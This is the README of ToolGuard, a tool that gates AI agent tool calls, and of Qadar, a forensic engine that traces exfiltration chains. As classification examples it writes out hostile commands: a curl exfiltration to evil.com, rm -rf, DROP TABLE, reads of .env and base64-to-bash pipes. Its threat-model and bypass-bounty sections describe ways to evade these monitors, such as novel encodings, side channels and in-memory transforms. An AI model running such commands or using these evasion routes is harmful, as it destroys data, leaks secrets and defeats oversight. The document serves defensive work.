<p align="center">
  <img src="docs/assets/toolguard-logo.png" alt="ToolGuard shield and execution-gate logo" width="190">
</p>

# ToolGuard

> **"Text guardrails didn't fail — execution governance was missing."**

[![License](https://img.shields.io/badge/license-Apache%202.0-blue.svg)](LICENSE)
[![Python](https://img.shields.io/badge/python-3.10%2B-blue)](https://www.python.org/)
[![CI](https://github.com/ptimizeroracle/toolguard/actions/workflows/ci.yml/badge.svg?branch=master)](https://github.com/ptimizeroracle/toolguard/actions/workflows/ci.yml)
[![Status](https://img.shields.io/badge/status-security%20preview-orange)](CHANGELOG.md)

**ToolGuard is a deterministic, out-of-process governance sidecar for AI agent tool-calls.**
It sits between any agent runtime and its tool/MCP servers, intercepts each
tool-call before execution, classifies the action on a compact risk taxonomy,
evaluates policy, and returns **allow / require-approval / deny** — enforced on
structured arguments, not natural-language prompts.

> **⚠️ Security Preview / Public Beta.**  ToolGuard is under active red-team
> review.  Classification is best-effort defense-in-depth — the real guarantee
> is **fail-closed + default-deny**.  Unknown encodings may evade the classifier;
> they are handled by the approval policy, not silently allowed.  [Send us a
> bypass](#threat-model--known-limitations) and we turn it into a regression test.

NeMo Guardrails and Llama Guard look at *text*. ToolGuard looks at what the
tool will actually *do*. It normalizes arguments, strips obfuscation attempts,
and makes a deterministic policy decision **before the tool server ever receives
the call**. Enforcement is out-of-process, **fail-closed by default**, and every
decision is written to a hash-chained append-only ledger that detects partial
edits ([integrity boundary](#ledger-integrity-what-the-chain-does-and-does-not-prove)).

## Agent calls in motion

![Agent requests allowed, blocked by ToolGuard, and correlated by Qadar](docs/assets/toolguard-qadar-live-catch.gif)

This 12-second replay was rendered from engine-produced outcomes and mirrors
the executable [Guard integration scenarios](tests/test_guard.py) and Qadar's
[five-hop BDD scenario](tests/test_qadar_bdd.py):

- a read-only inspection is **allowed** and reaches the tool;
- a destructive shell call is **denied before MCP** by the default fail-closed
  approval path;
- Qadar correlates a recorded five-event session and emits a
  **CONFIRMED, severity-8 finding** with the complete provenance path.

The distinction matters: ToolGuard is the inline prevention boundary. Qadar is
the evidence and correlation layer; the third lane is deliberately shown as a
session replay, not as a second inline blocker. A compact
[MP4 version](docs/assets/toolguard-qadar-live-catch.mp4) is available for
presentations.

## System overview

![ToolGuard execution-governance path and Qadar evidence path](docs/assets/toolguard-qadar-overview.png)

The solid path is the execution boundary: ToolGuard normalizes and classifies a
structured tool call, evaluates policy, obtains approval where required, and
records the decision before an allowed call can reach the tool server. The
dotted path is evidence, not execution: Qadar consumes observable session events
to reconstruct data-flow and ordering violations. Qadar remains a
**security-preview** component and does not observe private model reasoning or
memory-only transformations.

---

## Why

In 2024–2025, multiple AI agent runtimes suffered production data-loss incidents
where an agent issued `DROP TABLE`, `rm -rf`, or `git push --force` and the text
guardrail saw a harmless-looking sentence. The guardrail was working as designed —
it was checking the wrong thing.

ToolGuard solves this at the execution layer. It normalizes tool-call arguments
(stripping SQL comments, shell escaping tricks, whitespace obfuscation), classifies
the action deterministically, and enforces policy **before execution**.

---

## Quickstart

### CLI (30 seconds)

```bash
pip install toolguard

# Check a read-only tool-call — ALLOW
toolguard check '{"tool":"shell","arguments":{"cmd":"ls"}}'

# Check a destructive tool-call — DENY (fail-closed with AutoDeny)
toolguard check '{"tool":"database","arguments":{"query":"DROP TABLE users"}}'

# Check with Rego policy
toolguard check --policy rego:policies/default.rego \
  '{"tool":"shell","arguments":{"cmd":"rm -rf /important/data"}}'

# JSON output with exit codes (0=ALLOW, 1=REQUIRE_APPROVAL, 2=DENY)
toolguard check --json --exit-code \
  '{"tool":"database","arguments":{"query":"SELECT 1"}}'

# Verify ledger integrity
toolguard verify-ledger ./decisions.ldg
```

### MCP Proxy (govern any MCP server)

```bash
# Wrap an existing MCP server — every tool-call is intercepted
toolguard serve --upstream 'python3 my_mcp_server.py'

# Connect to a remote MCP server via HTTP
toolguard serve --upstream http://localhost:8000/mcp

# With a specific approval broker
toolguard serve --upstream 'python3 my_server.py' --approve cli
```

### Docker

```bash
docker build -t toolguard .
docker run --rm toolguard toolguard check '{"tool":"shell","arguments":{"cmd":"ls"}}'
docker run --rm toolguard toolguard verify-ledger /ledger/decisions.ldg
```

### Python API

```python
from toolguard import Guard

guard = Guard()
decision = await guard.evaluate({"tool": "shell", "arguments": {"cmd": "rm -rf /important/data"}})

print(decision.action)  # DecisionAction.DENY (AutoDeny default)
print(decision.risk_class)  # RiskClass.DESTRUCTIVE
print(
    decision.reason
)  # "destructive action requires human approval: 'rm -rf /important/data' (approval denied — no human available)"
```

The agent runtime checks `decision.action` and either executes, awaits human
approval, or rejects — before the tool server is touched.

### Rego Policy Engine (OPA)

ToolGuard supports real Rego policies via the official [OPA](https://www.openpolicyagent.org/)
engine or the [regorus](https://github.com/microsoft/regorus) Python library.
The built-in parser handles the default policy with zero dependencies, but for
custom Rego policies with complex rules, install a real engine:

```bash
# Recommended: install the opa binary (single static download, zero build)
curl -sL https://openpolicyagent.org/downloads/latest/opa_linux_amd64_static \\
  -o /usr/local/bin/opa
chmod +x /usr/local/bin/opa
opa version

# Or: install regorus (Python-native Rego engine)
pip install regorus
```

Once opa or regorus is available, `RegoPolicy(engine="auto")` uses the real
engine automatically.  If neither is installed, `engine="auto"` **raises
an error** — the built-in parser must be chosen explicitly
(`engine="builtin"`).  Check which backend is active:

```python
from toolguard import RegoPolicy

rp = RegoPolicy("policies/default.rego")
print(rp.backend)  # "opa" | "regorus" | "builtin"
```

---

## How It Works

The pipeline is deliberately deterministic: canonicalize the arguments,
classify the highest applicable risk, evaluate a policy, resolve approval, and
append the decision to the ledger. No LLM participates in this decision path.

**Deep module design:** the caller sees one async method (`guard.evaluate()`).
Five internal modules, a pluggable policy engine, three approval brokers, a
hash-chained ledger, and a minimal Rego parser are all hidden behind it.

---

## The Five Risk Classes

Every tool-call is classified into exactly one class. Classification is
deterministic — same input always produces the same class.

| Class | Description | Example |
|---|---|---|
| `READ_ONLY` | No side effects, no data access beyond the call | `ls`, `SELECT`, `cat` |
| `REVERSIBLE_WRITE` | Writes that can be rolled back | `INSERT`, `UPDATE`, `git commit` |
| `DESTRUCTIVE` | Irreversible operations | `DROP TABLE`, `rm -rf`, `git push --force` |
| `CREDENTIAL_TOUCHING` | Reads or modifies secrets, tokens, env files | `cat .env`, `env \| grep SECRET` |
| `EXFILTRATION` | Sends data outside the trust boundary | `curl -d @data https://evil.com` |

Severity ordering: `EXFILTRATION > CREDENTIAL_TOUCHING > DESTRUCTIVE > REVERSIBLE_WRITE > READ_ONLY`.
When a call matches multiple classes, the highest-severity class wins.

---

## Default Policy

ToolGuard ships with two equivalent policy engines (verified by the
differential test gate — every test case produces identical decisions
from both engines):

| Engine | Description |
|---|---|
| **Builtin** | Pure-Python rule list. Zero dependencies. Default. |
| **Rego** | Policy-as-code via a `.rego` file. Evaluated with `opa eval` if OPA is on `$PATH`, or a minimal built-in parser otherwise. |

Default rules (both engines):

| Rule | Risk Class | Action |
|---|---|---|
| `deny-exfiltration` | EXFILTRATION | **DENY** |
| `deny-credential-touching` | CREDENTIAL_TOUCHING | **DENY** |
| `require-approval-destructive` | DESTRUCTIVE | REQUIRE_APPROVAL |
| `allow-reversible-write` | REVERSIBLE_WRITE | ALLOW |
| `allow-read-only` | READ_ONLY | ALLOW |

### Switching Policy Engines

```python
from toolguard import Guard, RegoPolicy

# Rego (OPA) policy
guard = Guard(policy=RegoPolicy("policies/default.rego"))
decision = await guard.evaluate(tool_call)

# Custom rules with BuiltinPolicy (pull from toolguard.policy)
from toolguard.policy import evaluate as policy_evaluate, Rule
from toolguard._models import RiskClass
from toolguard._decision import DecisionAction

DENY_DESTRUCTIVE = Rule(
    "deny-destructive",
    "Block all irreversible destructive operations",
    lambda _call, risk: risk == RiskClass.DESTRUCTIVE,
    DecisionAction.DENY,
    "destructive action denied: '{command}'",
)
```

Custom rules completely replace the defaults — pass your own list to
`BuiltinPolicy` or author your own `.rego` file.

---

## Approval Brokers

When policy returns `REQUIRE_APPROVAL`, Guard invokes the configured
approval broker. The common path (ALLOW/DENY) skips this entirely.

| Broker | Behavior | Use when |
|---|---|---|
| **AutoDeny** _(default)_ | Turns every REQUIRE_APPROVAL into DENY | No human wired in — safe by default |
| **WebhookApproval** | POSTs the decision to an external endpoint for human review | Automated approval pipelines |
| **CliApproval** | Prompts on the terminal for yes/no | Interactive development/debugging |

```python
from toolguard import Guard, WebhookApproval, CliApproval

# Webhook-based approval
guard = Guard(approver=WebhookApproval("https://approvals.example.com"))

# Interactive CLI approval
guard = Guard(approver=CliApproval())
```

All brokers are **fail-closed**: timeouts, transport errors, and ambiguous
responses all result in `ApprovalOutcome.DENIED`.

---

## The Decision Ledger

Every `guard.evaluate()` call writes a record to an append-only JSONL ledger:

```json
{"prev_hash":"27fc68...","hash":"186b94...","decision":{...},"tool_call":{...},"ts":1719600000.0}
```

Each record's hash incorporates the previous record's hash — standard
Merkle-Damgård construction on a linear log. Mutating any past record
invalidates every subsequent hash.

```python
from toolguard.ledger import Ledger

ledger = Ledger("./decisions.ldg")
assert ledger.verify_chain()  # True → chain is intact
```

```bash
# CLI verification
toolguard verify-ledger ./decisions.ldg
# Ledger integrity OK: ./decisions.ldg
```

---

## Multi-Schema Normalization

ToolGuard normalizes all major AI agent tool-call conventions. Unknown
or malformed schemas are **denied immediately** (fail-closed, never open).

| Schema | Example |
|---|---|
| MCP / generic | `{"tool": "shell", "arguments": {"cmd": "rm -rf /"}}` |
| OpenAI function-call | `{"function": {"name": "run_shell", "arguments": "{\"cmd\": \"rm -rf /\"}"}}` |
| OpenAI top-level | `{"arguments": "{\"cmd\": \"rm -rf /\"}"}` |
| Anthropic | `{"name": "run_shell", "input": {"cmd": "rm -rf /"}}` |

Argument keys recognized: `tool`, `name`, `arguments`, `input`, `args`, `parameters`.

Obfuscation is stripped during normalization — SQL comments (`--`), shell
comments (`#`), and whitespace tricks are removed so `DrOp   TaBLe  x; -- safe`
becomes `drop table x;` before classification.

---

## Framework Integrations

### OpenAI Agents SDK

```python
from agents import Agent, Runner, function_tool
from toolguard import Guard
from toolguard.integrations.openai_agents import guard_tools


@function_tool
def delete_user(user_id: str) -> str:
    """Delete a user account."""
    return f"Deleted {user_id}"


guard = Guard()
agent = Agent(
    name="assistant",
    tools=guard_tools(guard)([delete_user]),
)

result = await Runner.run(agent, "Delete user 42")
```

`guard_tools()` wraps every tool with governance checks. If Guard returns DENY
or REQUIRE_APPROVAL, a `ToolGuardBlockedError` is raised, which the SDK surfaces
to the model as a tool-call error — the dangerous action never executes.

### MCP (Model Context Protocol)

ToolGuard acts as a transparent MCP proxy — your agent runtime connects to
ToolGuard, and ToolGuard connects to the real MCP server:

![Agent runtime routed through the ToolGuard MCP proxy](docs/assets/toolguard-mcp-proxy.png)

```bash
toolguard serve --upstream 'python3 my_mcp_server.py'
```

All tool-calls pass through the governance pipeline before reaching the
upstream server. Blocked calls never reach the real tool.

---

## Comparison

ToolGuard is **out-of-process, argument-level governance** — it operates on the
structured tool-call payload, not the surrounding natural-language conversation.

| | ToolGuard | NeMo Guardrails | Guardrails-AI | Veto |
|---|---|---|---|---|
| **Governs** | Tool-call arguments | Conversation text | Input/output validation | Conversation text |
| **Architecture** | Out-of-process sidecar | In-process | In-process | In-process / proxy |
| **Default posture** | Fail-closed | Configurable | Configurable | Configurable |
| **Policy language** | Rego (OPA) + built-in | Colang (custom DSL) | Python / YAML | Python / YAML |
| **Deterministic** | Yes (pure-function classifier) | Partially (ML-based rails) | Partially | No (LLM-based) |
| **Ledger / audit trail** | Yes (hash-chained) | No | No | No |
| **MCP native** | Yes (proxy server) | No | No | No |
| **Approval brokers** | Webhook + CLI + AutoDeny | No | No | No |
| **Obfuscation-resistant** | Yes (comment stripping, normalization) | Partial | Partial | No |

**Key distinction:** NeMo Guardrails, Guardrails-AI, and Veto inspect the
*text* of the conversation to decide whether an action is safe. ToolGuard
inspects the *structured tool-call arguments* — the actual command that
will execute. A text guardrail might approve "clean up old records" while
ToolGuard blocks the corresponding `DROP TABLE` because it classifies the
SQL, not the surrounding prose.

ToolGuard is designed to sit *behind* text guardrails — they filter what
the agent says; ToolGuard filters what the agent **does**.

---

## Architecture

```
  ┌──────────────────────────────────────────────────────────┐
  │  Guard.evaluate(tool_call)                                │
  │                                                           │
  │  ┌─────────┐  ┌──────┐  ┌────────┐  ┌──────────┐  ┌────┐ │
  │  │normalize│─►│ risk │─►│ policy │─►│ approval │─►│ldgr│ │
  │  └─────────┘  └──────┘  └────────┘  └──────────┘  └────┘ │
  │       │           │          │             │          │   │
  │   canonical    exactly    ALLOW /        broker     hash- │
  │   form of       one of   REQUIRE_APPROVAL invoked  chain │
  │   arguments   5 classes  / DENY       only for    append │
  │                          (plugin)     APPROVAL           │
  └──────────────────────────────────────────────────────────┘
```

### Plugin Architecture

The Guard depends only on two protocols — `PolicyEngine` and `ApprovalBroker` —
never on concrete implementations:

```
toolguard.protocols
    ├── PolicyEngine        ← BuiltinPolicy, RegoPolicy
    └── ApprovalBroker      ← AutoDeny, WebhookApproval, CliApproval
```

Add a new policy engine or approval channel by implementing the protocol and
passing it to `Guard()`.

---

## Full Demo

```bash
python3 examples/pocketos_demo.py
```

Reproduces the class of incident where an agent tries to delete production data:
`DROP TABLE users` and `rm -rf /important/data` are both intercepted and
classified as DESTRUCTIVE before execution. The hash-chained ledger is
verified at the end.

---

## Development

```bash
pip install -e ".[dev]"

# Build the native Rust kernel (qadar-core). Required: the wiring gate in
# tests/test_qadar_native_wiring.py FAILS by design when it is absent, because
# it proves the Kani-proven lattice/sink kernel is load-bearing in the live
# Python path rather than a decorative import.
pip install ./qadar-core

python3 -m pytest -q          # 1095 passed, 1 skipped
python3 -m pytest --cov=toolguard --cov-report=term-missing
```

See [CONTRIBUTING.md](CONTRIBUTING.md) for the full development guide,
test organization, and pull request process.

---

## Threat Model & Known Limitations

ToolGuard is **defense-in-depth**, not a complete security boundary. Understanding
its limits is essential to deploying it safely:

### What ToolGuard protects against
- **Known destructive shell/SQL patterns** — `rm -rf`, `DROP TABLE`, `git push --force`,
  `mkfs`, writes to block devices, interpreter wrappers (`python -c`, `bash -c`,
  `node -e`) that contain destructive inner commands, **pipe-to-interpreter**
  (`cat f | sh`, `base64 -d | bash`), **Windows/PowerShell** destructive
  (`Remove-Item`, `del /f`, `rd /s`, `format C:`), and **Git destructive**
  (`git clean -fdx`, `git branch -D`, `git reset --hard`).
- **Known exfiltration vectors** — `curl -d`, `wget --post-data`, `nc`, and structured
  HTTP POST/PUT/PATCH to external URLs with body payloads.
- **Credential exposure** — reads of `.env`, SSH keys, cloud credentials, API tokens.
- **Obfuscation attempts** — SQL comments (`--`), shell comments (`#`), whitespace tricks,
  case manipulation, **Unicode homoglyphs** (Cyrillic `а`/`о`/`р`/`с` → ASCII), **fullwidth**
  characters (NFKC), **hex escapes** (`\x72\x6d`), **zero-width characters** (`\u200b`), and
  **`${IFS}`** separators are all stripped before classification.

### What ToolGuard does NOT protect against
- **Novel encodings** — the classifier is pattern-based.  An attacker who invents a
  new encoding or obfuscation technique not in the pattern corpus may evade classification.
  The default-deny policy and approval broker are the backstop for unclassified calls.
  (v1.3 covers: fullwidth, Cyrillic homoglyphs, zero-width chars, hex escapes, IFS.)
- **Logic bombs** — code that appears benign at classification time but becomes
  destructive at execution time (e.g. time-of-check vs time-of-use races).
- **Side-channel exfiltration** — data encoded in DNS lookups, timing channels,
  or steganographic outputs that don't match known exfiltration signatures.
- **Compromised upstream tools** — if the tool server itself is malicious, ToolGuard
  can only inspect the arguments passed to it.

### The real guarantee
ToolGuard's strongest guarantee is not its classifier — it's the combination of:

1. **Fail-closed by default** — if ToolGuard cannot confidently classify a call,
   it denies it.
2. **Default-deny policy** — a custom policy that matches nothing returns DENY, not ALLOW.
3. **Approval broker backstop** — REQUIRE_APPROVAL decisions become DENY until a human
   is explicitly wired in (AutoDeny default).

### Ledger integrity: what the chain does and does not prove

Every decision is appended to a SHA-256 hash chain, where each record's hash
covers its predecessor's. We want to be precise about what that buys, because
"tamper-evident" is often claimed more broadly than it is earned.

**It detects partial mutation.** Edit, delete, insert, reorder, or rewrite the
hash field of a record without recomputing everything after it, and
`verify_chain()` fails. This covers accidental corruption and careless tampering.

**It does not detect a consistent whole-file rewrite.** The chain is anchored at
`GENESIS`, a public constant — not a secret, not an externally witnessed value.
Records are not signed. An adversary with write access to the ledger file can
drop the record they dislike, recompute the chain from `GENESIS`, and
`verify_chain()` returns `True`. Nothing binds the file to the history that
actually happened.

```
$ toolguard verify-ledger audit.jsonl
Ledger chain intact: audit.jsonl
  Note: this proves the chain is internally consistent, not that it is complete.
```

We pin this boundary with a regression test
(`tests/test_ledger.py::test_whole_file_rewrite_is_not_detected`) so it cannot
quietly become a false claim later.

Closing the gap means binding the head to something the adversary does not
control — an HMAC or signature per record, or publishing the head hash to an
append-only external witness. That is [issue #15](../../issues/15). Until it
lands, the ledger is tamper-evident *against partial edits*; treat filesystem
permissions and off-box log shipping as load-bearing, not optional.

### Send us a bypass
We treat bypass reports as the most valuable input.  If you find a destructive or
exfiltration tool-call that ToolGuard classifies as ALLOW, please report it.
We turn every confirmed bypass into a regression test in `tests/test_semantic_bypass.py`
so it's never missed again.  See [CONTRIBUTING.md](CONTRIBUTING.md) for how to report.

---

## Bypass Bounty

> **"Text guardrails didn't fail — execution governance was missing."**
> Can you get a destructive tool-call past ToolGuard?  It becomes a permanent
> regression test.  You get credit in the Hall of Fame.

ToolGuard's denylist classifier can never catch everything — that's the
structural truth of any pattern-based approach.  We turn that weakness into
our moat: every confirmed bypass is frozen as a regression test, the corpus
grows, and the product hardens with every submission.

**Safe by construction:** submissions are only classified (`evaluate()`);
ToolGuard **never executes** the tool-call.  No real systems are touched.

```bash
# Submit a bypass
toolguard bounty verify my_bypass.json

# If confirmed, freeze it permanently
toolguard bounty add my_bypass.json
```

[**Read the full bounty program →**](BOUNTY.md)

[**Submit a bypass →**](https://github.com/ptimizeroracle/toolguard/issues/new?template=bypass_report.yml)

---

## Qadar — Forensic Engine

> **"ToolGuard blocks; Qadar proves."**

> **⚠️ Security Preview.**  Qadar is an early-stage forensic engine.  It
> operates on observable tool-call arguments only (content-partial ceiling).
> See [limitations](#what-qadar-does-not-catch) below.  Determinism is the
> guarantee, not omniscience.

**Qadar** is a deterministic, fail-closed forensic engine that reasons over
an agent's tool-call trajectory.  Where ToolGuard blocks dangerous calls
*before execution*, Qadar analyzes the *session trace after the fact* to
surface where sensitive data could have leaked and where ordering contracts
were violated — with a cryptographic commitment for each finding, recorded on a
hash-chained ledger
([integrity boundary](#ledger-integrity-what-the-chain-does-and-does-not-prove)).

### Why Qadar

Stateless gateways see individual tool-calls in isolation — they can flag
`http.post(secret)` but cannot prove that the secret *arrived there from
a previous file read*.  Real exfiltration attacks chain multiple calls:
read a key → base64 it → split across requests → egress.  Flat logs miss
the chain; Qadar traces it.

Qadar's two pillars answer two distinct questions:

1. **Dataflow (Pillar 1):** did sensitive data flow from a source to an
   egress sink through a chain of tool calls?
2. **Temporal (Pillar 2):** were ordering contracts violated — was a
   destructive action taken without prior authorization?  Did the agent
   act after a failure signal?

Both pillars are **deterministic, fail-closed, and replayable** — same
event sequence always produces identical findings (INV4).

### The Hero Demo: Multi-Step Exfiltration with Proof

This is what stateless gateways cannot do.  A payment key flows through
**five** tool calls before reaching an external host:

```
e1: read_secret("/etc/secrets/payment.key")       ← taint birth
e2: compute_hash(input="/etc/secrets/payment.key") ← data-dep 1
e3: db.cache(value="/etc/secrets/payment.key")     ← data-dep 2
e4: file.write(data="/etc/secrets/payment.key")    ← data-dep 3
e5: http.post(body="/etc/secrets/payment.key")     ← egress sink
```

Qadar produces:

```
🔴 CONFIRMED  finding_id=demo-run-001-0001
   source:   e1 (birth)
   sink:     e5 (egress)
   provenance: e1 → e2 → e3 → e4 → e5   (5-hop chain)
   commitment: a49864cc... (HMAC-SHA256)
```

The provenance path is a **data-dependency chain** — each hop consumed an
actual value from the previous event's arguments.  Pure causal sequencing
(parent→child) never propagates taint (INV2 — no over-taint).

The Finding itself stays inside the trust boundary.  Only a **value-free
ProofRecord** crosses it — containing the commitment, tier, class, and
event-id refs, but **never the raw secret value** (INV8).

```bash
python3 examples/qadar_exfil_demo.py
```

### Ordering Contracts (Pillar 2)

Qadar's temporal monitors check that sensitive actions obey ordering
contracts.  The three hard-frozen contracts:

| Contract | Rule | Example violation |
|----------|------|-------------------|
| **C1** — auth-before-action | Sensitive action must be preceded by authentication | Refund processed with no prior login |
| **C2** — no-act-after-failure | No state-changing action after an unrecovered failure | Deploy after failed health check |
| **C3** — log-before-destructive | Destructive action must be preceded by an audit record | `DROP TABLE` with no prior log event |

Each violation carries a **witness trace** — the exact events and state
transitions that prove the contract was broken.

**Entity-key isolation.**  By default monitors key state by `run_id`, but
when a tool-call event carries an entity-identifying argument
(`resource_id`, `order_id`, `account_id`, or `user_id` — any string value),
state is scoped to that entity.  Auth for order-A does NOT authorise
order-B in the same run, and a failure on service-A does NOT block
legitimate writes on service-B.  No configuration required — the convention
is automatic.

### Quickstart (Python API)

```python
from qadar import QadarSession, TaintEngine, MonitorSet
from qadar.sources import SourceDetector, SourceDetectorConfig
from qadar.sinks import SinkClassifier
from qadar.declass import DeclassPolicy
from qadar.domain import Label, ToolCallEvent

# Configure source detection — what counts as "sensitive"
source_config = SourceDetectorConfig()
source_config.sensitive_paths = {
    "/etc/secrets/*.key": Label.PAYMENT_KEY,
}
source_config.sensitive_tool_classes = {
    "read_secret": Label.CREDENTIAL,
}

# Build the session
session = QadarSession(
    taint_engine=TaintEngine(
        source_detector=SourceDetector(source_config, run_salt="my-salt"),
        sink_classifier=SinkClassifier(),
        declass_policy=DeclassPolicy(),
        run_id="run-001",
        run_salt="my-salt",
    ),
    monitor_set=MonitorSet(),
    run_id="run-001",
    run_salt="my-salt",
)

# Feed events — the engine produces findings as they detect
for event in stream:
    findings = session.observe(event)
    for f in findings:
        if f.tier == "CONFIRMED":
            print(f"🔴 LEAK: {f.evidence['provenance_path']}")

print(f"Ledger intact: {session.verify_chain()}")
```

### Architecture

![Qadar deterministic data-flow and temporal-analysis architecture](docs/assets/qadar-forensic-engine.png)

### What Qadar Catches

- **Multi-step exfiltration chains** — provenance traces the full data-dependency
  path from source to sink across an arbitrary number of intermediate calls.
- **Direct leaks** — secret value read in one call, egressed in the next.
- **Ordering-contract violations** — auth-before-action, no-act-after-failure,
  log-before-destructive.
- **Label-only egress** — sensitive data class reaches an unauthorized sink
  (🟡 POSSIBLE finding even without a concrete value match).

### What Qadar Does NOT Catch (Content-Partial Ceiling)

Qadar observes **tool-call arguments only** — the structured data that passes
through the agent's tool interface.  It is blind to:

- **Memory-only transforms** — if the agent reads a secret, base64-encodes it
  *in memory*, and egresses the encoded form, the commitment won't match.
  (S4 in the BDD suite — a documented MISS, not a bug.)
- **Implicit flows** — information leaked through *which* tool was called or
  *when*, rather than through argument values.
- **Agent reasoning** — Qadar has no access to the model's weights, context
  window, or internal state.  It sees only the tool-call event stream.
- **Value-pattern label granularity** — the detect-secrets layer (value-pattern
  birth) detects only credential-format secrets (AWS keys, GitHub tokens,
  private keys, high-entropy strings).  It cannot produce ``Label.PII`` or
  ``Label.PAYMENT_KEY`` because detect-secrets has no PII or payment-key
  detectors.  PII and payment-key classification must be configured via the
  *declared-resources* or *tool-class* birth layers.  (Not a bug — an honest
  reflection of the upstream detector's scope.)

**The guarantee is determinism, not omniscience.**  Qadar's findings are
auditable because they are replayable — same events, same salt → identical
findings, identical ledger root, every time.  When a finding fires, it fires
with cryptographic proof of the data-dependency path.  When it doesn't, the
ceiling is documented, not hidden.

### Development

```bash
pip install -e ".[qadar,dev]"
pip install ./qadar-core                     # native Rust kernel (see Development)
python3 -m pytest tests/test_qadar_*.py -v   # Qadar suite
python3 examples/qadar_exfil_demo.py          # Demo
```

---

## License

ToolGuard is licensed under the Apache License 2.0. See [LICENSE](LICENSE) for the full text.
